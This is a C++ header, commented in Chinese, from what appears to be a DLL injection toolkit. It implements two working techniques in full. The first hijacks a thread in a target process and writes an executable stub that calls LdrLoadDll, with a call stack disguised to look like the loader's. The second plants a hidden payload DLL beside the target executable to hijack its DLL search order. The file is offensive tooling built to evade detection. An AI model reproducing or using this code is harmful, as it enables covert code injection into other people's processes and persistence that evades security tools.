// LdrShuffleMethods.h - LdrShuffle / DLL Blocking（C++ 版）
#pragma once

#include "IInjectMethod.h"
#include "InjectUtils.h"

namespace receipt {

// ============ LdrShuffle（加载器入口洗牌） ============
struct LdrShuffleMethod : IInjectMethod {
    const wchar_t* name() const override { return L"LdrShuffle（加载器入口洗牌）"; }
    const wchar_t* description() const override { return L"以伪造的加载器调用栈形态调用 ntdll!LdrLoadDll 加载 DLL，使 DllMain 的调用栈回溯落在 ntdll 加载器内部，而非远程线程。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        uint32_t tid = InjectUtils::FindThread(ctx.pid);
        if (tid == 0)
            return InjectResult::failure(L"未找到目标线程");

        HANDLE hThread = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME, FALSE, tid);
        if (!hThread)
            return InjectResult::failure(L"OpenThread 失败：" + std::to_wstring(GetLastError()));

        void* ldrLoadDll = ResolveLdrLoadDll();
        if (!ldrLoadDll) {
            CloseHandle(hThread);
            return InjectResult::failure(L"LdrLoadDll 地址解析失败");
        }

        std::wstring pathWithNull = MakeNullTerminated(ctx.dllPath);
        size_t pathByteLen = pathWithNull.size() * sizeof(wchar_t);
        uint32_t total = static_cast<uint32_t>(pathByteLen + 0x400);
        void* region = VirtualAllocEx(ctx.processHandle, nullptr, total, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!region) {
            CloseHandle(hThread);
            return InjectResult::failure(L"VirtualAllocEx 失败");
        }

        uint64_t pathAddr = reinterpret_cast<uint64_t>(region);
        uint64_t usAddr = pathAddr + pathByteLen + 0x20;
        uint64_t moduleHandleAddr = usAddr + 0x20;

        SIZE_T written = 0;
        if (!WriteProcessMemory(ctx.processHandle, region, pathWithNull.c_str(), pathByteLen, &written)) {
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread);
            return InjectResult::failure(L"写路径失败");
        }

        // 写 UNICODE_STRING
        uint16_t pathLen = static_cast<uint16_t>(ctx.dllPath.size() * 2);
        uint8_t us[16] = {0};
        memcpy(us, &pathLen, 2);
        uint16_t maxLen = pathLen + 2;
        memcpy(us + 2, &maxLen, 2);
        memcpy(us + 8, &pathAddr, 8);
        WriteProcessMemory(ctx.processHandle, reinterpret_cast<void*>(usAddr), us, 16, &written);

        if (SuspendThread(hThread) == (DWORD)-1) {
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread);
            return InjectResult::failure(L"SuspendThread 失败");
        }

        CONTEXT threadCtx{};
        threadCtx.ContextFlags = CONTEXT_FULL;
        if (!GetThreadContext(hThread, &threadCtx)) {
            ResumeThread(hThread);
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread);
            return InjectResult::failure(L"GetThreadContext 失败");
        }

        uint64_t originalRip = threadCtx.Rip;
        uint64_t newStack = pathAddr + pathByteLen + 0x300;
        WriteProcessMemory(ctx.processHandle, reinterpret_cast<void*>(newStack), &originalRip, 8, &written);
        WriteProcessMemory(ctx.processHandle, reinterpret_cast<void*>(newStack + 8), &originalRip, 8, &written);

        // stub：sub rsp,0x28; xor rcx,rcx; xor rdx,rdx; mov r8,us; mov r9,module; mov rax,ldr; call; add rsp,0x28; ret
        std::vector<uint8_t> stub;
        EmitBytes(stub, {0x48, 0x83, 0xEC, 0x28});
        EmitBytes(stub, {0x48, 0x33, 0xC9});
        EmitBytes(stub, {0x48, 0x33, 0xD2});
        EmitBytes(stub, {0x49, 0xB8}); EmitU64(stub, usAddr);
        EmitBytes(stub, {0x49, 0xB9}); EmitU64(stub, moduleHandleAddr);
        EmitBytes(stub, {0x48, 0xB8}); EmitU64(stub, (uint64_t)ldrLoadDll);
        EmitBytes(stub, {0xFF, 0xD0});
        EmitBytes(stub, {0x48, 0x83, 0xC4, 0x28});
        EmitBytes(stub, {0xC3});

        void* stubAddr = reinterpret_cast<void*>(pathAddr + pathByteLen + 0x80);
        DWORD oldProt = 0;
        if (!VirtualProtectEx(ctx.processHandle, region, total, PAGE_EXECUTE_READWRITE, &oldProt)) {
            ResumeThread(hThread);
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread);
            return InjectResult::failure(L"VirtualProtectEx 失败");
        }
        WriteProcessMemory(ctx.processHandle, stubAddr, stub.data(), stub.size(), &written);

        threadCtx.Rip = reinterpret_cast<uint64_t>(stubAddr);
        threadCtx.Rsp = newStack;
        if (!SetThreadContext(hThread, &threadCtx)) {
            ResumeThread(hThread);
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread);
            return InjectResult::failure(L"SetThreadContext 失败");
        }

        ResumeThread(hThread);
        CloseHandle(hThread);
        Sleep(800);

        wchar_t buf[128];
        swprintf_s(buf, L"LdrShuffle 注入已触发 → PID %u，线程 %u（调用栈伪装为加载器）", ctx.pid, tid);
        return InjectResult::success(buf);
    }
};

// ============ DLL Blocking / Ruy-Lopez（DLL 阻断劫持） ============
struct DllBlockingMethod : IInjectMethod {
    const wchar_t* name() const override { return L"DLL 阻断劫持（Ruy-Lopez）"; }
    const wchar_t* description() const override { return L"预占目标进程会搜索的 DLL 名（搜索顺序劫持），使加载器加载我们的文件而非系统 DLL。不改内存、不建线程，纯文件级劫持。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        std::wstring exePath = InjectUtils::GetProcessExePath(ctx.pid);
        if (exePath.empty())
            return InjectResult::failure(L"无法获取目标进程可执行文件路径");

        std::wstring exeDir = exePath;
        size_t pos = exeDir.find_last_of(L"\\/");
        if (pos == std::wstring::npos)
            return InjectResult::failure(L"无法确定目标目录");
        exeDir = exeDir.substr(0, pos);

        std::wstring targetDllName = ctx.dllPath;
        size_t namePos = targetDllName.find_last_of(L"\\/");
        if (namePos != std::wstring::npos) targetDllName = targetDllName.substr(namePos + 1);

        std::wstring dest = exeDir + L"\\" + targetDllName;
        if (!CopyFileW(ctx.dllPath.c_str(), dest.c_str(), FALSE))
            return InjectResult::failure(L"复制载荷到目标目录失败：" + std::to_wstring(GetLastError()));
        SetFileAttributesW(dest.c_str(), FILE_ATTRIBUTE_HIDDEN);

        wchar_t buf[512];
        swprintf_s(buf, L"DLL 阻断劫持已部署 → %s（目标进程下次按需加载同名 DLL 时命中，实现搜索顺序劫持）", dest.c_str());
        return InjectResult::success(buf);
    }
};

} // namespace receipt
